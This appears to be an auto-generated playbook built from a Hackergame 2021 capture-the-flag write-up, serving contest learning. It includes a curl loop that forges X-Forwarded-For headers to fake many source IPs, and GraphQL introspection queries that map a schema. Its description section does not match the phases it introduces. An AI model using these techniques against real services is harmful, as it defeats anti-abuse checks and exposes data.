# renbaoshuo

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3339CAF21AAABB4E`
> Repository: USTC-Hackergame/hackergame2021-writeups
> Original path: players/renbaoshuo/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2021-writeups/blob/080dd9779d857ac1f1483688c8b1892b038f6da2/players/renbaoshuo/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

点击 Next 键，发现页面的 URL 后多了个 ?page=1 ，结合第一个页面中的 1970-01-01 字样，可以判断出来 page 参数应为比赛期间的 Unix 时间戳。 示例：http://{target_ip}:10000/?page=1635002186

## Concept

点击 Next 键，发现页面的 URL 后多了个 ?page=1 ，结合第一个页面中的 1970-01-01 字样，可以判断出来 page 参数应为比赛期间的 Unix 时间戳。 示例：http://{target_ip}:10000/?page=1635002186

## Objective

Reproduce the documented solution for renbaoshuo and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- FLAG 助力大红包
- 透明的文件
- 轻度失忆
- 图之上的信息

## Tools

curl

## Phases

### flag_recovery: FLAG 助力大红包

查看点击助力按钮后的浏览器请求可以发现请求时有一个名为 IP 的参数，尝试修改这个参数发现会报错提示前后端检测 IP 不一致，那么考虑添加 X-Forwarded-For 头伪造经过代理的来源 IP 地址即可。 比赛平台的速率限制为每秒最多请求一次，所以在每次请求后还需要等待 1 秒。

```bash
for ((i=0; $i <= 255; i = ($i + 1))); do
    curl "http://{target_ip}:10888/invite/$invite_id" -H "X-Forwarded-For: $i.11.45.14" -d "ip=$i.11.45.14"
    sleep 1
done
```

### analysis: 透明的文件

本题与 ANSI Escape Code 有关。 首先需要将文件中的 [ 替换成 \033[ ，然后再找一个支持显示 ANSI 控制码的终端输出。 然后发现一片空白，啥也没有。 捣鼓到快怀疑人生才发现终端上的某些字符被遮挡了，进而想到这个脚本可能清除了终端上某些地方的字符来显示 flag 。 先编写一个复读函数用来填满终端： 再配合上方替换好的文件输出即可，效果如图。

```bash
repeat() {
    for ((i = 1; $i <= $1; i = ($i + 1))); do
        echo -n "▉"
    done
}
```

### analysis: 轻度失忆

使用 putchar() 函数即可解决此问题。

```cpp
#include 

int main() {
    putchar('H');
    putchar('e');
    putchar('l');
    putchar('l');
    putchar('o');
    putchar(',');
    putchar(' ');
    putchar('w');
    putchar('o');
    putchar('r');
    putchar('l');
    putchar('d');
    putchar('!');
    putchar('\n');
    return 0;
}
```

### analysis: 图之上的信息

可以使用 schema 字段查询所有存在的类型： 发现一个名为 GUser 的类型，再构造一个语句查询类型结构： 顺便获取了下 GNote 类型的结构： 进行查询即可得到 flag ：

Documented artifact:
{
  __schema {
    types {
      name
    }
  }
}

### analysis: 图之上的信息 (command 2)

可以使用 schema 字段查询所有存在的类型： 发现一个名为 GUser 的类型，再构造一个语句查询类型结构： 顺便获取了下 GNote 类型的结构： 进行查询即可得到 flag ：

Documented artifact:
{
  __type(name: "GUser") {
    name
    fields {
      name
      type {
        name
        kind
        ofType {
          name
          kind
        }
      }
    }
  }
}

## Source

- Repository: `USTC-Hackergame/hackergame2021-writeups`
- Path: `players/renbaoshuo/README.md`
- Commit: `080dd9779d857ac1f1483688c8b1892b038f6da2`
- URL: https://github.com/USTC-Hackergame/hackergame2021-writeups/blob/080dd9779d857ac1f1483688c8b1892b038f6da2/players/renbaoshuo/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
